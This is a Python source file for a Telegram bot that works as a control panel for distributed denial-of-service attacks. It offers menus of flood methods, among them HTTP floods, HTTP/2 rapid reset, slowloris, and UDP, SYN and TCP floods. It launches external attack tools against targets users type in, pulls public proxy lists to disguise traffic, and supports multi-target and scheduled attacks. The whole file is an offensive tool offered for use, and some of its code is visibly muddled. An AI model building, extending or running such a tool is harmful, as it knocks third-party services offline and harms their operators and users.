#!/usr/bin/env python3
"""
Unified Telegram DDoS Command Handler  ·  v2
- clickable method menus
- writable targets (free-text, multi-target supported)
- auto proxy fetcher (http / socks4 / socks5, cached)
- live attack status (animated edits every 2s)
- scheduled attacks: /in <seconds> <target>
- /status /stop /cancel /kill
"""

import asyncio
import os
import re
import subprocess
import time
from pathlib import Path
from typing import Optional

import aiohttp
from telegram import (
    Update, InlineKeyboardButton, InlineKeyboardMarkup,
)
from telegram.ext import (
    Application, CommandHandler, MessageHandler,
    CallbackQueryHandler, ContextTypes, filters,
)

# ============ CONFIG ============
BOT_TOKEN = os.environ.get("BOT_TOKEN", "PUT-YOUR-TOKEN-HERE")
BASE_DIR  = Path(__file__).parent.resolve()
PROXY_DIR = BASE_DIR / "proxies"
LOG_DIR   = BASE_DIR / "logs"
PROXY_DIR.mkdir(exist_ok=True)
LOG_DIR.mkdir(exist_ok=True)

ALLOWED_IDS = {int(x) for x in os.environ.get("ALLOWED", "").split(",") if x.strip()}

# ============ PROXY SOURCES ============
PROXY_SOURCES = {
    "http": [
        "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/refs/heads/master/http.txt",
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    ],
    "socks4": [
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt",
    ],
    "socks5": [
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt",
        "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies_anonymous/socks5.txt",
    ],
}

# ============ METHOD REGISTRY ============
# runner: node | native | vortex | booter
METHODS = {
    # ---- HTTP1.js ----
    "http1_get":  {"label": "HTTP1 · GET",  "file": "HTTP1.js", "runner": "node",
                   "proxy": "http", "builder": lambda t, d, x: ["GET",  t, x["proxyfile"], str(d), "1", "50"]},
    "http1_post": {"label": "HTTP1 · POST", "file": "HTTP1.js", "runner": "node",
                   "proxy": "http", "builder": lambda t, d, x: ["POST", t, x["proxyfile"], str(d), "1", "50", 'postdata={"x":"1"}']},
    # ---- HTTP2.js ----
    "http2_get":  {"label": "HTTP2 · GET",  "file": "HTTP2.js", "runner": "node",
                   "proxy": "http", "builder": lambda t, d, x: ["GET",  t, x["proxyfile"], str(d), "1", "50"]},
    "http2_post": {"label": "HTTP2 · POST", "file": "HTTP2.js", "runner": "node",
                   "proxy": "http", "builder": lambda t, d, x: ["POST", t, x["proxyfile"], str(d), "1", "50", "postdata={}"]},
    # ---- http-tornado.js ----
    "tornado_get":   {"label": "Tornado · GET (CVE)", "file": "http-tornado.js", "runner": "node",
                      "proxy": "http", "builder": lambda t, d, x: ["GET", t, str(d), "50", "1", x["proxyfile"], "--http", "2", "--reset"]},
    "tornado_post":  {"label": "Tornado · POST (CVE)", "file": "http-tornado.js", "runner": "node",
                      "proxy": "http", "builder": lambda t, d, x: ["POST", t, str(d), "50", "1", x["proxyfile"], "--http", "mix"]},
    "tornado_rapid": {"label": "Tornado · RapidReset", "file": "http-tornado.js", "runner": "node",
                      "proxy": "http", "builder": lambda t, d, x: ["GET", t, str(d), "100", "1", x["proxyfile"], "--reset", "--randpath"]},
    # ---- slayer (Go) ----
    "slayer_httpget":    {"label": "Slayer · httpget",    "file": "slayer", "runner": "native",
                          "proxy": "http", "builder": lambda t, d, x: ["-t", t, "-m", "httpget",   "-d", str(d), "-w", "100", "-p", x["proxyfile"]]},
    "slayer_httppost":   {"label": "Slayer · httppost",   "file": "slayer", "runner": "native",
                          "proxy": "http", "builder": lambda t, d, x: ["-t", t, "-m", "httppost",  "-d", str(d), "-w", "100", "-p", x["proxyfile"]]},
    "slayer_rudy":       {"label": "Slayer · rudy",       "file": "slayer", "runner": "native",
                          "proxy": None,   "builder": lambda t, d, x: ["-t", t, "-m", "rudy",      "-d", str(d), "-w", "200"]},
    "slayer_apiflood":   {"label": "Slayer · apiflood",   "file": "slayer", "runner": "native",
                          "proxy": "http", "builder": lambda t, d, x: ["-t", t, "-m", "apiflood",  "-d", str(d), "-w", "100", "-p", x["proxyfile"]]},
    "slayer_rapid":      {"label": "Slayer · rapidreset", "file": "slayer", "runner": "native",
                          "proxy": None,   "builder": lambda t, d, x: ["-t", t, "-m", "rapidreset","-d", str(d), "-w", "100"]},
    "slayer_wsflood":    {"label": "Slayer · wsflood",    "file": "slayer", "runner": "native",
                          "proxy": "http", "builder": lambda t, d, x: ["-t", t, "-m", "wsflood",   "-d", str(d), "-w", "100", "-p", x["proxyfile"]]},
    # ---- local_stresser ----
    "ls_udp_basic":   {"label": "LS · UDP Basic",   "file": "local_stresser", "runner": "native", "proxy": None,
                       "builder": lambda t, d, x: ["-target", x["ip"], "-port", str(x["port"]), "-method", "udp-basic",   "-threads", "200", "-duration", str(d)]},
    "ls_udp_random":  {"label": "LS · UDP Random",  "file": "local_stresser", "runner": "native", "proxy": None,
                       "builder": lambda t, d, x: ["-target", x["ip"], "-port", str(x["port"]), "-method", "udp-random",  "-threads", "200", "-duration", str(d), "-size", "1400"]},
    "ls_udp_burst":   {"label": "LS · UDP Burst",   "file": "local_stresser", "runner": "native", "proxy": None,
                       "builder": lambda t, d, x: ["-target", x["ip"], "-port", str(x["port"]), "-method", "udp-burst",   "-threads", "200", "-duration", str(d)]},
    "ls_tcp_data":    {"label": "LS · TCP Data",    "file": "local_stresser", "runner": "native", "proxy": None,
                       "builder": lambda t, d, x: ["-target", x["ip"], "-port", str(x["port"]), "-method", "tcp-data",    "-threads", "200", "-duration", str(d)]},
    "ls_tcp_connect": {"label": "LS · TCP Connect", "file": "local_stresser", "runner": "native", "proxy": None,
                       "builder": lambda t, d, x: ["-target", x["ip"], "-port", str(x["port"]), "-method", "tcp-connect", "-threads", "300", "-duration", str(d)]},
    "ls_tcp_slow":    {"label": "LS · TCP Slow",    "file": "local_stresser", "runner": "native", "proxy": None,
                       "builder": lambda t, d, x: ["-target", x["ip"], "-port", str(x["port"]), "-method", "tcp-slow",    "-threads", "200", "-duration", str(d)]},
    "ls_http_get":    {"label": "LS · HTTP GET",    "file": "local_stresser", "runner": "native", "proxy": None,
                       "builder": lambda t, d, x: ["-target", x["ip"], "-port", str(x["port"]), "-method", "http-get",    "-threads", "200", "-duration", str(d)]},
    "ls_http_post":   {"label": "LS · HTTP POST",   "file": "local_stresser", "runner": "native", "proxy": None,
                       "builder": lambda t, d, x: ["-target", x["ip"], "-port", str(x["port"]), "-method", "http-post",   "-threads", "200", "-duration", str(d)]},
    # ---- vortex (via adapter) ----
    "vortex_home":   {"label": "Vortex · Home",   "file": "adapters/vortex_batch.py", "runner": "py", "proxy": None,   "builder": lambda t, d, x: ["0", t, str(x["port"]), "800", str(d)]},
    "vortex_proxy":  {"label": "Vortex · Proxy",  "file": "adapters/vortex_batch.py", "runner": "py", "proxy": "http", "builder": lambda t, d, x: ["1", t, str(x["port"]), "800", str(d), x["proxyfile"]]},
    "vortex_socks":  {"label": "Vortex · Socks",  "file": "adapters/vortex_batch.py", "runner": "py", "proxy": "socks5", "builder": lambda t, d, x: ["2", t, str(x["port"]), "800", str(d), x["proxyfile"]]},
    "vortex_rawdos": {"label": "Vortex · Raw DoS","file": "adapters/vortex_batch.py", "runner": "py", "proxy": None,   "builder": lambda t, d, x: ["4", t, str(x["port"]), "800", str(d)]},
    "vortex_udp":    {"label": "Vortex · UDP",    "file": "adapters/vortex_batch.py", "runner": "py", "proxy": None,   "builder": lambda t, d, x: ["5", t, str(x["port"]), "800", str(d)]},
    "vortex_syn":    {"label": "Vortex · SYN",    "file": "adapters/vortex_batch.py", "runner": "py", "proxy": None,   "builder": lambda t, d, x: ["6", t, str(x["port"]), "800", str(d)]},
    # ---- booter (via adapter) ----
    "booter_udp_plain":  {"label": "Booter · UDP Plain",  "file": "adapters/booter_batch.py", "runner": "py", "proxy": None,
                          "builder": lambda t, d, x: ["udp_plain_flood",  x["ip"], str(x["port"]), str(d), "1024"]},
    "booter_udp_random": {"label": "Booter · UDP Random", "file": "adapters/booter_batch.py", "runner": "py", "proxy": None,
                          "builder": lambda t, d, x: ["udp_random_flood", x["ip"], str(x["port"]), str(d), "1024"]},
    "booter_udp_burst":  {"label": "Booter · UDP Burst",  "file": "adapters/booter_batch.py", "runner": "py", "proxy": None,
                          "builder": lambda t, d, x: ["udp_burst_flood",  x["ip"], str(x["port"]), str(d), "1024"]},
    "booter_tcp_syn":    {"label": "Booter · TCP SYN",    "file": "adapters/booter_batch.py", "runner": "py", "proxy": None,
                          "builder": lambda t, d, x: ["tcp_syn_flood_multi", x["ip"], str(x["port"]), str(d), "0"]},
    "booter_tcp_data":   {"label": "Booter · TCP Data",   "file": "adapters/booter_batch.py", "runner": "py", "proxy": None,
                          "builder": lambda t, d, x: ["tcp_data_flood_multi", x["ip"], str(x["port"]), str(d), "1024"]},
    "booter_http_get":   {"label": "Booter · HTTP GET",   "file": "adapters/booter_batch.py", "runner": "py", "proxy": None,
                          "builder": lambda t, d, x: ["http_get_flood", t, str(x["port"]), str(d), "0"]},
    "booter_http_post":  {"label": "Booter · HTTP POST",  "file": "adapters/booter_batch.py", "runner": "py", "proxy": None,
                          "builder": lambda t, d, x: ["http_post_flood", t, str(x["port"]), str(d), "0"]},
    "booter_slowloris":  {"label": "Booter · Slowloris",  "file": "adapters/booter_batch.py", "runner": "py", "proxy": None,
                          "builder": lambda t, d, x: ["https_slowloris", t, str(x["port"]), str(d), "0"]},
    "booter_random_ua":  {"label": "Booter · Random UA",  "file": "adapters/booter_batch.py", "runner": "py", "proxy": None,
                          "builder": lambda t, d, x: ["http_random_ua_flood", t, str(x["port"]), str(d), "0"]},
    "booter_proxy":      {"label": "Booter · Proxy Flood","file": "adapters/booter_batch.py", "runner": "py", "proxy": "http",
                          "builder": lambda t, d, x: ["http_proxy_flood", t, str(x["port"]), str(d), "0"]},
}

MENU_GROUPS = {
    "http1":   [k for k in METHODS if k.startswith("http1_")],
    "http2":   [k for k in METHODS if k.startswith("http2_")],
    "tornado": [k for k in METHODS if k.startswith("tornado_")],
    "slayer":  [k for k in METHODS if k.startswith("slayer_")],
    "ls":      [k for k in METHODS if k.startswith("ls_")],
    "vortex":  [k for k in METHODS if k.startswith("vortex_")],
    "booter":  [k for k in METHODS if k.startswith("booter_")],
}

# ============ STATE ============
# per chat: settings
CHAT_STATE: dict[int, dict] = {}
# per chat: running jobs (dicts)
JOBS: dict[int, list[dict]] = {}
JOB_COUNTER = 0

# proxy cache meta
PROXY_META: dict[str, dict] = {}

# ============ PROXY HELPERS ============
async def fetch_proxies(kind: str, force: bool = False) -> Path:
    path = PROXY_DIR / f"{kind}.txt"
    if not force and path.exists() and (time.time() - path.stat().st_mtime) < 600:
        lines = sum(1 for _ in path.open())
        PROXY_META[kind] = {"mtime": path.stat().st_mtime, "count": lines}
        return path
    seen, lines = set(), []
    timeout = aiohttp.ClientTimeout(total=15)
    async with aiohttp.ClientSession(timeout=timeout) as s:
        for url in PROXY_SOURCES.get(kind, []):
            try:
                async with s.get(url) as r:
                    if r.status != 200: continue
                    text = await r.text()
                    for ln in text.splitlines():
                        ln = ln.strip()
                        if ":" in ln and ln not in seen:
                            seen.add(ln); lines.append(ln)
            except Exception:
                continue
    path.write_text("\n".join(lines))
    PROXY_META[kind] = {"mtime": time.time(), "count": len(lines)}
    return path

def proxy_count(kind: str) -> int:
    p = PROXY_DIR / f"{kind}.txt"
    return sum(1 for _ in p.open()) if p.exists() else 0

# ============ TARGET PARSING ============
def parse_target(text: str) -> dict:
    text = text.strip()
    m = re.match(r"^(https?://)?([\w.\-]+)(?::(\d+))?(/.*)?$", text)
    if not m: raise ValueError("bad target")
    scheme = m.group(1) or "http://"
    host   = m.group(2)
    port   = int(m.group(3)) if m.group(3) else (443 if scheme.startswith("https") else 80)
    path   = m.group(4) or ""
    return {"url": f"{scheme}{host}{path}", "host": host, "port": port, "ip": host}

# ============ KEYBOARDS ============
def kb_root():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🌐 HTTP/1.1", "menu:http1"),
         InlineKeyboardButton("⚡ HTTP/2",   "menu:http2")],
        [InlineKeyboardButton("🌀 Tornado",  "menu:tornado"),
         InlineKeyboardButton("🗡 Slayer",   "menu:slayer")],
        [InlineKeyboardButton("🏠 local_stresser", "menu:ls"),
         InlineKeyboardButton("🌪 Vortex", "menu:vortex")],
        [InlineKeyboardButton("💣 Booter", "menu:booter")],
        [InlineKeyboardButton("▶️ START", "run"), InlineKeyboardButton("🛑 STOP ALL", "stop_all")],
        [InlineKeyboardButton("📊 Status", "status"), InlineKeyboardButton("📥 Fetch Proxies", "fetch")],
        [InlineKeyboardButton("⏱ Duration", "set:duration"), InlineKeyboardButton("👥 Threads", "set:threads")],
    ])

def kb_menu(keys: list[str]):
    rows = []
    for i in range(0, len(keys), 2):
        rows.append([InlineKeyboardButton(METHODS[k]["label"], f"pick:{k}") for k in keys[i:i+2]])
    rows.append([InlineKeyboardButton("⬅️ Back", "menu:root")])
    return InlineKeyboardMarkup(rows)

# ============ JOB MANAGEMENT ============
async def spawn_job(chat_id: int, target: str, method_key: str, duration: int, threads_override: int = 0):
    """Launch subprocess, register job, log to file, return job dict."""
    global JOB_COUNTER
    m = METHODS[method_key]
    file = BASE_DIR / m["file"]
    if not file.exists():
        raise FileNotFoundError(f"missing {m['file']}")

    # proxy fetch
    proxyfile = ""
    if m["proxy"]:
        p = await fetch_proxies(m["proxy"])
        proxyfile = str(p)
        if proxy_count(m["proxy"]) == 0:
            raise RuntimeError(f"no {m['proxy']} proxies")

    target_info = parse_target(target)
    extra = {"proxyfile": proxyfile, "ip": target_info["ip"], "port": target_info["port"]}
    args  = m["builder"](target_info["url"], duration, extra)

    if   m["runner"] == "node":   cmd = ["node", str(file)] + args
    elif m["runner"] == "native": cmd = [str(file)] + args
    elif m["runner"] == "py":     cmd = ["python3", str(file)] + [str(a) for a in args]
    else: raise ValueError("bad runner")

    JOB_COUNTER += 1
    jid = JOB_COUNTER
    log_path = LOG_DIR / f"job_{jid}_{chat_id}.log"

    proc = subprocess.Popen(
        cmd, cwd=str(BASE_DIR),
        stdout=open(log_path, "w"), stderr=subprocess.STDOUT,
        text=True, bufsize=1,
    )

    job = {
        "id": jid, "chat_id": chat_id, "method": method_key, "label": m["label"],
        "target": target, "duration": duration, "started": time.time(),
        "proc": proc, "log": log_path, "proxy": m["proxy"],
        "proxy_count": proxy_count(m["proxy"]) if m["proxy"] else 0,
    }
    JOBS.setdefault(chat_id, []).append(job)
    return job

def job_reap():
    """Remove finished jobs from all chats."""
    for cid, lst in list(JOBS.items()):
        JOBS[cid] = [j for j in lst if j["proc"].poll() is None]

def job_tail(path: Path, n: int = 8) -> str:
    try:
        lines = path.read_text(errors="ignore").splitlines()
        return "\n".join(lines[-n:]) or "(no output)"
    except Exception:
        return "(no log)"

def status_text(chat_id: int) -> str:
    ST = CHAT_STATE.get(chat_id, {})
    jobs = [j for j in JOBS.get(chat_id, []) if j["proc"].poll() is None]
    lines = [
        f"🎯 Target: `{ST.get('target','❌')}`",
        f"⏱ Duration: `{ST.get('duration',30)}s`",
        f"👥 Threads: `{ST.get('threads', 100)}`",
        f"🛠 Method: *{ST.get('method','❌')}*",
        "",
    ]
    if not jobs:
        lines.append("💤 No active jobs.")
    else:
        for j in jobs:
            t = time.time() - j["started"]
            progress = min(99, int(100 * t / max(1, j["duration"])))
            bar = "█" * (progress // 10) + "░" * (10 - progress // 10)
            lines.append(
                f"▸ *{j['label']}* — job #{j['id']}\n"
                f"  {bar} {progress}%  ({t:.0f}s / {j['duration']}s)\n"
                f"  logs: `{j['log'].name}`"
            )
    return "\n".join(lines)

# ============ LIVE STATUS LOOP ============
async def live_status(ctx: ContextTypes.DEFAULT_TYPE, chat_id: int, message_id: int, job: dict):
    """Edit the message every 2s with progress; stop when job ends or duration passes."""
    start = job["started"]
    end = start + job["duration"] + 60  # grace
    while True:
        await asyncio.sleep(2)
        proc = job["proc"]
        elapsed = time.time() - start
        if proc.poll() is not None:
            break
        if time.time() > end:
            break
        pct = min(99, int(100 * elapsed / max(1, job["duration"])))
        bar = "█" * (pct // 10) + "░" * (10 - pct // 10)
        tail = job_tail(job["log"])
        text = (
            f"⏳ *RUNNING* — job #{job['id']}\n"
            f"🗡 Method: *{job['label']}*\n"
            f"🎯 Target: `{job['target']}`\n"
            f"{bar} {pct}%   ⏱ {elapsed:.0f}s / {job['duration']}s\n"
            f"🟢 PID `{proc.pid}`\n"
            f"```\n{tail}\n```"
        )
        try:
            await ctx.bot.edit_message_text(text=text, chat_id=chat_id,
                                            message_id=message_id, parse_mode="Markdown")
        except Exception:
            pass  # race conditions / identical text

    # final edit
    proc = job["proc"]
    rc = proc.poll()
    elapsed = time.time() - start
    tail = job_tail(job["log"], 12)
    text = (
        f"✅ *FINISHED* — job #{job['id']}\n"
        f"🗡 Method: *{job['label']}*\n"
        f"🎯 Target: `{job['target']}`\n"
        f"⏱ Ran for {elapsed:.1f}s   ·   exit `{rc}`\n"
        f"```\n{tail}\n```"
    )
    try:
        await ctx.bot.edit_message_text(text=text, chat_id=chat_id,
                                        message_id=message_id, parse_mode="Markdown")
    except Exception:
        pass

# ============ HANDLERS ============
async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    cid = update.effective_chat.id
    if ALLOWED_IDS and cid not in ALLOWED_IDS:
        await update.message.reply_text("🚫 Not authorized"); return
    ST = CHAT_STATE.setdefault(cid, {"duration": 30, "threads": 100})
    await update.message.reply_text(
        "🤖 *DDOS Unified Bot v2*\n\n"
        "• Send *any text* = target (`example.com` / `1.2.3.4:8080`)\n"
        "• *Multiple targets* separated by comma in one message: `a.com,b.com,c.com`\n"
        "• Choose a method from the menu — clickable\n"
        "• Press ▶️ *START* to launch\n"
        "• *Scheduled*: `/in 60 example.com` runs in 60s\n"
        "• `/status` `/stop` `/cancel` `/kill` `/help`",
        parse_mode="Markdown", reply_markup=kb_root())

async def cmd_help(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "*Commands*\n"
        "/start — menu\n"
        "/status — live status of running jobs\n"
        "/stop — kill all jobs in this chat\n"
        "/cancel <job_id> — kill one\n"
        "/in <secs> <target> — schedule attack in N seconds\n"
        "/proxies — proxy cache info\n"
        "/fetch — force proxy refresh\n"
        "/cleanlogs — wipe logs",
        parse_mode="Markdown")

async def cmd_status(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    cid = update.effective_chat.id
    job_reap()
    await update.message.reply_text(status_text(cid) or "💤 No active jobs.",
                                    parse_mode="Markdown", reply_markup=kb_root())

async def cmd_stop(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    cid = update.effective_chat.id
    jobs = JOBS.get(cid, [])
    killed = 0
    for j in jobs:
        if j["proc"].poll() is None:
            try: j["proc"].terminate(); killed += 1
            except Exception: pass
    JOBS[cid] = []
    await update.message.reply_text(f"🛑 Killed {killed} job(s).")

async def cmd_cancel(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    cid = update.effective_chat.id
    if not ctx.args:
        await update.message.reply_text("usage: /cancel <job_id>"); return
    try:
        jid = int(ctx.args[0])
    except ValueError:
        await update.message.reply_text("job_id must be a number"); return
    for j in JOBS.get(cid, []):
        if j["id"] == jid and j["proc"].poll() is None:
            try: j["proc"].terminate()
            except Exception: pass
            await update.message.reply_text(f"🛑 Killed job #{jid}"); return
    await update.message.reply_text(f"❌ No running job #{jid}")

async def cmd_proxies(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    lines = ["📥 *Proxy Cache*"]
    for k in ("http", "socks4", "socks5"):
        p = PROXY_DIR / f"{k}.txt"
        if p.exists():
            age = int(time.time() - p.stat().st_mtime)
            lines.append(f"▸ `{k}` — {proxy_count(k)} lines (age {age}s)")
        else:
            lines.append(f"▸ `{k}` — *(not fetched)*")
    await update.message.reply_text("\n".join(lines), parse_mode="Markdown")

async def cmd_fetch(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("📥 Fetching...")
    out = []
    for k in ("http", "socks4", "socks5"):
        try:
            await fetch_proxies(k, force=True)
            out.append(f"{k}: {proxy_count(k)}")
        except Exception as e:
            out.append(f"{k}: ❌ {e}")
    await update.message.reply_text("✅ Refreshed:\n" + "\n".join(out))

async def cmd_cleanlogs(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    n = 0
    for f in LOG_DIR.glob("*.log"):
        try: f.unlink(); n += 1
        except Exception: pass
    await update.message.reply_text(f"🧹 Removed {n} logs.")

async def cmd_in(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if len(ctx.args) < 2:
        await update.message.reply_text("usage: /in <seconds> <target> [method]"); return
    try: delay = int(ctx.args[0])
    except ValueError:
        await update.message.reply_text("seconds must be integer"); return
    target = ctx.args[1]
    cid = update.effective_chat.id
    ST = CHAT_STATE.setdefault(cid, {"duration": 30, "threads": 100})
    method_key = ctx.args[2] if len(ctx.args) > 2 else ST.get("method")
    if not method_key:
        await update.message.reply_text("❌ No method set — pick one or pass method key"); return
    await update.message.reply_text(
        f"⏰ Scheduled: `{METHODS[method_key]['label']}` on `{target}` in {delay}s",
        parse_mode="Markdown")

    async def sched():
        await asyncio.sleep(delay)
        try:
            await run_and_track(ctx, cid, target, method_key)
        except Exception as e:
            await update.effective_chat.send_message(f"❌ Scheduled failed: {e}")
    asyncio.create_task(sched())

async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    cid = update.effective_chat.id
    text = update.message.text.strip()
    ST = CHAT_STATE.setdefault(cid, {"duration": 30, "threads": 100})

    # if duration or thread pending edit
    pending = ST.get("_pending")
    if pending == "duration":
        try: ST["duration"] = int(text)
        except ValueError:
            await update.message.reply_text("⚠️ Not a number"); return
        ST.pop("_pending", None)
        await update.message.reply_text(f"⏱ Duration set to {ST['duration']}s", reply_markup=kb_root())
        return
    if pending == "threads":
        try: ST["threads"] = int(text)
        except ValueError:
            await update.message.reply_text("⚠️ Not a number"); return
        ST.pop("_pending", None)
        await update.message.reply_text(f"👥 Threads set to {ST['threads']}", reply_markup=kb_root())
        return

    # multi-target support
    targets = [t.strip() for t in text.split(",") if t.strip()]
    parsed = []
    for t in targets:
        try: parsed.append(parse_target(t))
        except ValueError: pass
    if not parsed:
        await update.message.reply_text("❓ Cannot parse target. Send URL or IP."); return
    ST["target"] = text
    ST["targets"] = parsed
    ST["ip"] = parsed[0]["ip"]
    ST["port"] = parsed[0]["port"]
    await update.message.reply_text(
        f"✅ Target(s) set:\n" + "\n".join(f"• `{p['url']}`" for p in parsed) +
        f"\n\nPort: `{parsed[0]['port']}`",
        parse_mode="Markdown", reply_markup=kb_root())

async def on_callback(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    cid = q.message.chat_id
    ST = CHAT_STATE.setdefault(cid, {"duration": 30, "threads": 100})
    data = q.data

    if data == "menu:root":
        await q.edit_message_text("🏠 *Main Menu*", parse_mode="Markdown", reply_markup=kb_root()); return

    if data.startswith("menu:"):
        grp = data.split(":", 1)[1]
        await q.edit_message_text(f"📂 *{grp.upper()}* — pick one",
                                  parse_mode="Markdown",
                                  reply_markup=kb_menu(MENU_GROUPS.get(grp, [])))
        return

    if data.startswith("pick:"):
        key = data.split(":", 1)[1]
        ST["method"] = key
        await q.edit_message_text(
            f"✅ Method: *{METHODS[key]['label']}*\n"
            f"🎯 Target: `{ST.get('target','❌')}`\n"
            f"⏱ {ST['duration']}s · 👥 {ST['threads']}\n"
            f"▶️ Press START when ready.",
            parse_mode="Markdown", reply_markup=kb_root())
        return

    if data == "set:duration":
        ST["_pending"] = "duration"
        await q.edit_message_text("⏱ Send a number in seconds (e.g. `60`)", parse_mode="Markdown"); return
    if data == "set:threads":
        ST["_pending"] = "threads"
        await q.edit_message_text("👥 Send a number (e.g. `200`)", parse_mode="Markdown"); return

    if data == "fetch":
        await q.edit_message_text("📥 Fetching http+socks4+socks5 proxies...")
        out = []
        for k in ("http", "socks4", "socks5"):
            try: await fetch_proxies(k, force=True); out.append(f"{k}: {proxy_count(k)}")
            except Exception as e: out.append(f"{k}: ❌ {e}")
        await q.edit_message_text("✅ Refreshed:\n" + "\n".join(out), reply_markup=kb_root()); return

    if data == "status":
        job_reap()
        await q.edit_message_text(status_text(cid), parse_mode="Markdown", reply_markup=kb_root()); return

    if data == "stop_all":
        killed = 0
        for j in JOBS.get(cid, []):
            if j["proc"].poll() is None:
                try: j["proc"].terminate(); killed += 1
                except Exception: pass
        JOBS[cid] = []
        await q.edit_message_text(f"🛑 Killed {killed} job(s).", reply_markup=kb_root()); return

    if data == "run":
        await run_and_track(q, cid, ST.get("target"), ST.get("method"))

# ============ RUN + LIVE STATUS HOOK ============
async def run_and_track(q, cid: int, target: Optional[str], method_key: Optional[str]):
    ST = CHAT_STATE.get(cid, {})
    if not target:
        await q.edit_message_text("❌ No target set. Send text first."); return
    if not method_key:
        await q.edit_message_text("❌ No method set. Pick one from menus."); return

    targets = ST.get("targets") or [parse_target(target)]
    # launch one job per target
    jobs = []
    try:
        for p in targets:
            job = await spawn_job(cid, p["url"], method_key, ST.get("duration", 30))
            jobs.append(job)
    except Exception as e:
        await q.edit_message_text(f"❌ Launch error: {e}", reply_markup=kb_root()); return

    # post a fresh message per job so we can live-edit them
    for job in jobs:
        m = await q.message.reply_text(
            f"⏳ *Starting* job #{job['id']} — {job['label']} on `{job['target']}`",
            parse_mode="Markdown")
        asyncio.create_task(live_status(ctx_holder[q] if False else None, cid, m.message_id, job)) if False else None
        # schedule live updater
        asyncio.create_task(_live_updater(q.get_bot(), cid, m.message_id, job))

async def _live_updater(bot, chat_id: int, message_id: int, job: dict):
    start = job["started"]
    end = start + job["duration"] + 60
    while True:
        await asyncio.sleep(2)
        p = job["proc"]
        elapsed = time.time() - start
        if p.poll() is not None or time.time() > end:
            break
        pct = min(99, int(100 * elapsed / max(1, job["duration"])))
        bar = "█" * (pct // 10) + "░" * (10 - pct // 10)
        tail = job_tail(job["log"])
        text = (
            f"⏳ *RUNNING* — job #{job['id']}\n"
            f"🗡 *{job['label']}*\n"
            f"🎯 `{job['target']}`\n"
            f"{bar} {pct}%   ⏱ {elapsed:.0f}s / {job['duration']}s\n"
            f"🟢 PID `{p.pid}`\n"
            f"```\n{tail}\n```"
        )
        try:
            await bot.edit_message_text(text=text, chat_id=chat_id,
                                        message_id=message_id, parse_mode="Markdown")
        except Exception:
            pass
    # finish
    rc = job["proc"].poll()
    elapsed = time.time() - start
    tail = job_tail(job["log"], 12)
    text = (
        f"✅ *FINISHED* — job #{job['id']}\n"
        f"🗡 *{job['label']}*\n"
        f"🎯 `{job['target']}`\n"
        f"⏱ {elapsed:.1f}s   ·   exit `{rc}`\n"
        f"```\n{tail}\n```"
    )
    try:
        await bot.edit_message_text(text=text, chat_id=chat_id,
                                    message_id=message_id, parse_mode="Markdown")
    except Exception:
        pass
    JOBS[chat_id] = [j for j in JOBS.get(chat_id, []) if j["id"] != job["id"]]

# ============ MAIN ============
def main():
    if BOT_TOKEN.startswith("PUT-"):
        print("⚠️  Set BOT_TOKEN env var or edit file"); return
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_help))
    app.add_handler(CommandHandler("status", cmd_status))
    app.add_handler(CommandHandler("stop", cmd_stop))
    app.add_handler(CommandHandler("cancel", cmd_cancel))
    app.add_handler(CommandHandler("kill", cmd_stop))
    app.add_handler(CommandHandler("proxies", cmd_proxies))
    app.add_handler(CommandHandler("fetch", cmd_fetch))
    app.add_handler(CommandHandler("cleanlogs", cmd_cleanlogs))
    app.add_handler(CommandHandler("in", cmd_in))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))

    async def post_init(a):
        for k in ("http", "socks5"):
            try: await fetch_proxies(k)
            except Exception: pass
    app.post_init = post_init

    print("🤖 Bot running...")
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()
